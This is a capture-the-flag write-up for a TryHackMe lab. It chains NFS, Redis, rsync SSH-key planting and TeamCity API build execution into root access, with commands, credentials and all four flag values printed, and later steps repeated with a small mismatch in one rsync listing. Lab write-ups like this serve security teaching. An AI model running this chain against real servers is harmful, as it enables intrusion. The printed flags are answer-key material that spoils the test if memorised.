# VulnNet: Internal — TryHackMe Writeup

**Challenge:** VulnNet: Internal  
**Category:** Linux  
**Difficulty:** Easy  
**Platform:** TryHackMe  
**Room:** tryhackme.com/room/vulnnetinternal  
**Target OS:** Linux (Ubuntu 20.04)  
**Writeup by:** zham  
**Tags:** linux  

---

## Description

VulnNet Entertainment set up internal services for business purposes. Your task is to perform a penetration test and report your findings by submitting the correct flags.

There are 4 flags to find: - services.txt — services flag - Internal flag — stored in Redis - user.txt — user flag - root.txt — root flag

## Background Knowledge (Read This First!)

### What is NFS?

NFS (Network File System) lets a server share a directory over the network so other machines can mount it and browse it like a local folder. If an NFS share is misconfigured and allows anyone to mount it, you get direct access to whatever files are inside — including config files that might contain credentials.

### What is Redis?

Redis is an in-memory database used to store data as key-value pairs. It is often used for caching and session management. If it is exposed without authentication — or with a weak password you can find elsewhere — you can dump everything stored inside it. Credentials, tokens, and sensitive data are commonly found there.

### What is Rsync?

Rsync is a tool for syncing files between machines. When exposed as a network service on port 873, it lets you list, download, and sometimes upload files to the server. If write access is enabled, you can upload files like an SSH public key to gain access.

### What is Base64?

Base64 is an encoding scheme that converts binary data into printable text. It is not encryption — it is just a different way of representing the same data. If you see a long string of letters and numbers ending in = or ==, it is almost certainly base64. You decode it with base64 -d and read what is actually inside.

### What is SSH Port Forwarding?

When you SSH into a machine, you can tunnel traffic through that connection using the -L flag. This lets you access services that are only listening on localhost of the remote machine, as if they were on your own machine. For example, -L 8111:localhost:8111 makes port 8111 of the remote machine accessible at localhost:8111 on your Kali.

### What is TeamCity?

TeamCity is a CI/CD platform from JetBrains. It lets developers automate building, testing, and deploying code. It has a build runner that can execute shell scripts. If TeamCity is running as root and you can authenticate to it, you can create a build job that runs arbitrary commands as root.

## Prerequisites

- Kali Linux
- TryHackMe VPN connected
- Tools: nmap, showmount, smbclient, rsync, redis-cli, sshpass, ssh, wget

## All Flags Summary

| Flag | Location | Value |
|---|---|---|
| Services Flag | /opt/shares/temp/services.txt | THM{0a09d51e488f5fa105d8d866a497440a} |
| Internal Flag | Redis key internal flag | THM{ff8e518addbbddb74531a724236a8221} |
| User Flag | /home/sys-internal/user.txt | THM{da7c20696831f253e0afaca8b83c07ab} |
| Root Flag | /root/root.txt | THM{e8996faea46df09dba5676dd271c60bd} |

## Attack Chain Summary

```bash
Nmap scan
   |
NFS mount (/opt/conf)
   |
Redis config → Redis password (B65Hx562F@ggAZ@F)
   |
Redis login → internal flag + authlist (base64)
   |
base64 decode → rsync credentials (Hcg3HP67@TW@Bc72v)
   |
Rsync access → user.txt + upload SSH key
   |
SSH login (sys-internal) → services.txt
   |
TeamCity running as root → SuperUser token
   |
TeamCity API → create build → execute command as root → root.txt
```

## Tools Used

| Tool | Purpose |
|---|---|
| nmap | Port scanning and service detection |
| showmount | List NFS exports |
| smbclient | List SMB shares |
| rsync | Access rsync shares and upload SSH key |
| redis-cli | Connect to Redis and dump keys |
| base64 -d | Decode base64-encoded rsync credentials |
| sshpass | Provide rsync password non-interactively |
| ssh -L | SSH with port forwarding tunnel for TeamCity |
| wget | Interact with TeamCity REST API |

## Key Takeaways

- **Enumerate every service** — NFS, SMB, Rsync, and Redis are all commonly misconfigured
- **Config files leak crede****ntials** — always check config files on mounted NFS shares
- **Redis stores sensitive data** — always run keys * to dump everything inside
- **Base64 is not encryption** — any suspicious-looking string is worth decoding
- **Rsync write access = SSH key upload** — if you can write files, you can plant a key
- **SSH tunneling reaches internal services** — use -L port:localhost:port to proxy through your shell
- **TeamCity running as root is dangerous** — its build runner executes commands with whatever privileges the service has
- **Save credentials as you find them** — in a chain like this you need earlier credentials in later steps

## Step 1: Connect to TryHackMe VPN

Before doing anything I connect to the TryHackMe VPN so I can reach the target.

![Terminal session showing the solve](assets/VulnNet-Internal/session.png)

```bash
┌──(zham㉿kali)-[/media/sf_downloads]
└─$ sudo openvpn ap-south-1-mimikatzhi-regular.ovpn
```

I wait until I see:

```bash
Initialization Sequence Completed
```

I keep this terminal open and open a new one.

## Step 2: Scan the Target

I run Nmap to see what is open.

```bash
┌──(zham㉿kali)-[/media/sf_downloads]
└─$ nmap -sV -sC 10.48.153.217
22/tcp   open  ssh         OpenSSH 8.2p1
111/tcp  open  rpcbind
139/tcp  open  netbios-ssn Samba smbd 4
445/tcp  open  netbios-ssn Samba smbd 4
873/tcp  open  rsync
2049/tcp open  nfs         3-4
9090/tcp filtered zeus-admin
```

A lot to work with. I have NFS on port 2049, Rsync on 873, SMB on 445, and SSH on 22. I start by enumerating all of them at once.

## Step 3: Enumerate All Services

I run three commands back to back to see what each service is exposing.

```bash
┌──(zham㉿kali)-[/media/sf_downloads]
└─$ showmount -e 10.48.153.217
Export list for 10.48.153.217:
/opt/conf *
```

The /opt/conf share is exported to everyone.

```bash
┌──(zham㉿kali)-[/media/sf_downloads]
└─$ rsync rsync://10.48.153.217/
files           Necessary home data
```

There is a files module on Rsync. I note this for later.

```bash
┌──(zham㉿kali)-[/media/sf_downloads]
└─$ smbclient -L //10.48.153.217 -N
Sharename       Type      Comment
shares          Disk      VulnNet Business Shares
```

SMB has a share called shares. I note that too. For now I focus on NFS since it requires no credentials.

## Step 4: Mount the NFS Share

I create a directory to mount the share into, then mount it.

```bash
┌──(zham㉿kali)-[/media/sf_downloads]
└─$ mkdir /tmp/nfs
└─$ sudo mount -t nfs 10.48.153.217:/opt/conf /tmp/nfs
└─$ ls /tmp/nfs
hp  init  opt  profile.d  redis  vim  wildmidi
```

There are config folders for multiple services. The redis folder is immediately interesting.

## Step 5: Find the Redis Password

I search the Redis config file for the requirepass directive, which is where the password is set.

```bash
┌──(zham㉿kali)-[/media/sf_downloads]
└─$ grep -i "requirepass" /tmp/nfs/redis/redis.conf
requirepass "B65Hx562F@ggAZ@F"
```

I have the Redis password.

## Step 6: Connect to Redis and Get the Internal Flag

I connect to Redis using the password I just found.

```bash
┌──(zham㉿kali)-[/media/sf_downloads]
└─$ redis-cli -h 10.48.153.217 -a "B65Hx562F@ggAZ@F"
```

Inside the Redis CLI I dump all keys.

```bash
10.48.153.217:6379> keys *
1) "authlist"
2) "int"
3) "tmp"
4) "marketlist"
5) "internal flag"
```

I read the internal flag key.

```bash
10.48.153.217:6379> get "internal flag"
THM{ff8e518addbbddb74531a724236a8221}
```

**FLAG 2 (Internal Flag):****THM{ff8e518addbbddb74531a724236a8221}**

## Step 7: Decode the Rsync Credentials from Redis

The authlist key sounds like it holds credentials. I list its contents.

```bash
10.48.153.217:6379> lrange authlist 0 -1
1) "QXV0aG9yaXphdGlvbiBmb3IgcnN5bmM6Ly9yc3luYy1jb25uZWN0QDEyNy4wLjAuMSB3aXRoIHBhc3N3b3JkIEhjZzNIUDY3QFRXQEJjNzJ2Cg=="
```

That is base64. I open a new terminal and decode it.

```bash
┌──(zham㉿kali)-[/media/sf_downloads]
└─$ echo "QXV0aG9yaXphdGlvbiBmb3IgcnN5bmM6Ly9yc3luYy1jb25uZWN0QDEyNy4wLjAuMSB3aXRoIHBhc3N3b3JkIEhjZzNIUDY3QFRXQEJjNzJ2Cg==" | base64 -d
Authorization for rsync://rsync-connect@127.0.0.1 with password Hcg3HP67@TW@Bc72v
```

Rsync credentials: - Username: rsync-connect - Password: Hcg3HP67@TW@Bc72v

## Step 8: Access Rsync and Get the User Flag

I list what is inside the files module now that I have credentials.

```bash
┌──(zham㉿kali)-[/media/sf_downloads]
└─$ rsync rsync://rsync-connect@10.48.153.217/files/
```

Password: Hcg3HP67@TW@Bc72v

```bash
drwxr-xr-x          4,096 2021/02/06 07:49:21 .
drwxr-xr-x          4,096 2021/02/06 07:49:21 sys-internal
```

I look inside sys-internal.

```bash
┌──(zham㉿kali)-[/media/sf_downloads]
└─$ rsync rsync://rsync-connect@10.48.153.217/files/sys-internal/
```

I see user.txt. I download it.

![The flag in the terminal output](assets/VulnNet-Internal/flag.png)

```bash
┌──(zham㉿kali)-[/media/sf_downloads]
└─$ rsync rsync://rsync-connect@10.48.153.217/files/sys-internal/user.txt /tmp/user.txt
└─$ cat /tmp/user.txt
THM{da7c20696831f253e0afaca8b83c07ab}
```

**FLAG 3 (User Flag):****THM{da7c20696831f253e0afaca8b83c07ab}**

## Step 9: Upload an SSH Key for Shell Access

Since Rsync has write access I can upload an SSH public key to get a real shell on the machine. I generate a key pair first.

```bash
┌──(zham㉿kali)-[/media/sf_downloads]
└─$ ssh-keygen -t rsa -f /tmp/id_rsa -N ""
└─$ cp /tmp/id_rsa.pub /tmp/authorized_keys
```

I upload the public key into the .ssh folder of sys-internal.

```bash
┌──(zham㉿kali)-[/media/sf_downloads]
└─$ sshpass -p 'Hcg3HP67@TW@Bc72v' rsync -av /tmp/authorized_keys rsync://rsync-connect@10.48.153.217/files/sys-internal/.ssh/
```

Now I SSH in. I also set up a port forward with -L 8111:localhost:8111 so I can reach TeamCity later from my Kali browser.

```bash
┌──(zham㉿kali)-[/media/sf_downloads]
└─$ ssh -i /tmp/id_rsa -L 8111:localhost:8111 sys-internal@10.48.153.217
```

I type yes when asked about the host. I am now inside the machine as sys-internal.

## Step 10: Find the Services Flag

I search the whole filesystem for a file called services.txt.

```bash
sys-internal@vulnnet-internal:~$ find / -name "services.txt" 2>/dev/null
/opt/shares/temp/services.txt
sys-internal@vulnnet-internal:~$ cat /opt/shares/temp/services.txt
THM{0a09d51e488f5fa105d8d866a497440a}
```

**FLAG 1 (Services Flag):****THM{0a09d51e488f5fa105d8d866a497440a}**

## Step 11: Find the TeamCity SuperUser Token

I check what is running as root.

```bash
sys-internal@vulnnet-internal:~$ ps aux | grep -i teamcity
```

TeamCity is running as root. That means if I can authenticate to its API and run a build job, those commands run as root.

TeamCity generates a SuperUser token that gets written to its log on startup. I pull the latest one.

```bash
sys-internal@vulnnet-internal:~$ grep "Super user authentication token" /TeamCity/logs/catalina.out | tail -1
[TeamCity] Super user authentication token: 4362134429413687970
```

I have the token.

## Step 12: Use TeamCity API to Read root.txt

TeamCity has a REST API. I use it to create a project, attach a build step that reads root.txt, and trigger a run. Since TeamCity runs as root, the shell script inside the build runs as root too.

First I create the project.

```bash
sys-internal@vulnnet-internal:~$ cat > /tmp/proj.xml << 'EOF'
<?xml version="1.0" encoding="UTF-8"?>
<newProjectDescription name="exploit" id="exploit">
  <parentProject locator="id:_Root"/>
</newProjectDescription>
EOF
sys-internal@vulnnet-internal:~$ wget -q --user="" --password="4362134429413687970" \
  --header="Content-Type:application/xml" \
  --post-file="/tmp/proj.xml" \
  "http://localhost:8111/app/rest/projects" -O /tmp/p.txt
```

Now I create the build type with the command I want to run.

```bash
sys-internal@vulnnet-internal:~$ cat > /tmp/bt.xml << 'EOF'
<?xml version="1.0" encoding="UTF-8"?>
<buildType name="getroot" id="getroot">
  <project id="exploit"/>
  <steps>
    <step type="simpleRunner">
      <properties>
        <property name="script.content" value="cat /root/root.txt > /tmp/root.txt; chmod 777 /tmp/root.txt"/>
        <property name="use.custom.script" value="true"/>
      </properties>
    </step>
  </steps>
</buildType>
EOF
sys-internal@vulnnet-internal:~$ wget -q --user="" --password="4362134429413687970" \
  --header="Content-Type:application/xml" \
  --post-file="/tmp/bt.xml" \
  "http://localhost:8111/app/rest/buildTypes" -O /tmp/bt.txt
```

Now I trigger the build.

```bash
sys-internal@vulnnet-internal:~$ cat > /tmp/run.xml << 'EOF'
<?xml version="1.0" encoding="UTF-8"?>
<build><buildType id="getroot"/></build>
EOF
sys-internal@vulnnet-internal:~$ wget -q --user="" --password="4362134429413687970" \
  --header="Content-Type:application/xml" \
  --post-file="/tmp/run.xml" \
  "http://localhost:8111/app/rest/buildQueue" -O /tmp/run.txt
```

I wait about 10 seconds for the build to execute, then read the output.

```bash
sys-internal@vulnnet-internal:~$ cat /tmp/root.txt
THM{e8996faea46df09dba5676dd271c60bd}
```

**FLAG 4 (Root Flag):****THM{e8996faea46df09dba5676dd271c60bd}**

## Step 2: Scan the Target (Nmap)

Replace `TARGET_IP` with your machine's IP from TryHackMe.

```bash
nmap -sV -sC 10.48.153.217
```

**Expected output (important ports):**
```
22/tcp   open  ssh         OpenSSH 8.2p1
111/tcp  open  rpcbind
139/tcp  open  netbios-ssn Samba smbd 4
445/tcp  open  netbios-ssn Samba smbd 4
873/tcp  open  rsync
2049/tcp open  nfs         3-4
9090/tcp filtered zeus-admin
```

**What we found:**
- NFS share (port 2049) — mount and explore files
- Rsync (port 873) — file sync service
- SMB (port 445) — file shares
- SSH (port 22) — remote access

---

## Step 4: Mount NFS Share

```bash
mkdir /tmp/nfs
sudo mount -t nfs 10.48.153.217:/opt/conf /tmp/nfs
ls /tmp/nfs
```

**You'll see folders like:** `hp  init  opt  profile.d  redis  vim  wildmidi`

---

## Step 5: Find Redis Password from NFS

The Redis config file contains the password:

```bash
grep -i "requirepass" /tmp/nfs/redis/redis.conf
```

**Result:**
```
requirepass "B65Hx562F@ggAZ@F"
```

✅ **Redis password found:** `B65Hx562F@ggAZ@F`

---

## Step 6: Connect to Redis and Get Internal Flag

```bash
redis-cli -h 10.48.153.217 -a "B65Hx562F@ggAZ@F"
```

Inside the Redis CLI, type:
```
keys *
```

You'll see:
```
1) "authlist"
2) "int"
3) "tmp"
4) "marketlist"
5) "internal flag"
```

Get the internal flag:
```
get "internal flag"
```

**Result:**
```
THM{ff8e518addbbddb74531a724236a8221}
```

✅ **FLAG 2 (Internal Flag): `THM{ff8e518addbbddb74531a724236a8221}`**

---

## Step 7: Decode Rsync Credentials from Redis

The `authlist` key contains base64-encoded rsync credentials:

```
lrange authlist 0 -1
```

Copy the base64 string and decode it in a new terminal:

```bash
echo "QXV0aG9yaXphdGlvbiBmb3IgcnN5bmM6Ly9yc3luYy1jb25uZWN0QDEyNy4wLjAuMSB3aXRoIHBhc3N3b3JkIEhjZzNIUDY3QFRXQEJjNzJ2Cg==" | base64 -d
```

**Result:**
```
Authorization for rsync://rsync-connect@127.0.0.1 with password Hcg3HP67@TW@Bc72v
```

✅ **Rsync credentials found:**
- Username: `rsync-connect`
- Password: `Hcg3HP67@TW@Bc72v`

---

## Step 8: Access Rsync and Find Flags

List files available via rsync:

```bash
rsync rsync://rsync-connect@10.48.153.217/files/
```
Password: `Hcg3HP67@TW@Bc72v`

**Result shows 3 user directories:** `ssm-user`, `sys-internal`, `ubuntu`

Explore sys-internal:
```bash
rsync rsync://rsync-connect@10.48.153.217/files/sys-internal/
```

Download user.txt:
```bash
rsync rsync://rsync-connect@10.48.153.217/files/sys-internal/user.txt /tmp/user.txt
cat /tmp/user.txt
```

**Result:**
```
THM{da7c20696831f253e0afaca8b83c07ab}
```

✅ **FLAG 3 (User Flag): `THM{da7c20696831f253e0afaca8b83c07ab}`**

---

## Step 9: Upload SSH Key for Shell Access

Generate a new SSH key pair:

```bash
ssh-keygen -t rsa -f /tmp/id_rsa -N ""
cp /tmp/id_rsa.pub /tmp/authorized_keys
```

Upload the public key to the target via rsync:

```bash
sshpass -p 'Hcg3HP67@TW@Bc72v' rsync -av /tmp/authorized_keys rsync://rsync-connect@10.48.153.217/files/sys-internal/.ssh/
```

Now SSH into the machine:

```bash
ssh -i /tmp/id_rsa -L 8111:localhost:8111 sys-internal@10.48.153.217
```

> The `-L 8111:localhost:8111` creates a tunnel to access TeamCity later.

Type `yes` if asked about host authenticity.

---

## Step 10: Find Services Flag

Once inside the SSH shell:

```bash
find / -name "services.txt" 2>/dev/null
```

**Result:** `/opt/shares/temp/services.txt`

```bash
cat /opt/shares/temp/services.txt
```

**Result:**
```
THM{0a09d51e488f5fa105d8d866a497440a}
```

✅ **FLAG 1 (Services Flag): `THM{0a09d51e488f5fa105d8d866a497440a}`**

---

## Step 11: Privilege Escalation via TeamCity

Check running processes:

```bash
ps aux | grep -i teamcity
```

TeamCity is running as **root**! Find the SuperUser token:

```bash
grep "Super user authentication token" /TeamCity/logs/catalina.out | tail -1
```

**Result:**
```
[TeamCity] Super user authentication token: 4362134429413687970
```

---

## If the Machine Resets (Quick Recovery)

If the machine expires and you get a new IP, run these in order:

```bash
# 1. Reconnect VPN
sudo openvpn /media/sf_downloads/ap-south-1-mimikatzhi-regular.ovpn

# 2. Recreate SSH key (in new terminal)
ssh-keygen -t rsa -f /tmp/id_rsa -N "" && cp /tmp/id_rsa.pub /tmp/authorized_keys

# 3. Re-upload SSH key
sshpass -p 'Hcg3HP67@TW@Bc72v' rsync -av /tmp/authorized_keys rsync://rsync-connect@NEW_IP/files/sys-internal/.ssh/

# 4. SSH with tunnel
ssh -i /tmp/id_rsa -L 8111:localhost:8111 sys-internal@NEW_IP

# 5. Get new TeamCity token (inside SSH)
grep "Super user authentication token" /TeamCity/logs/catalina.out | tail -1
```
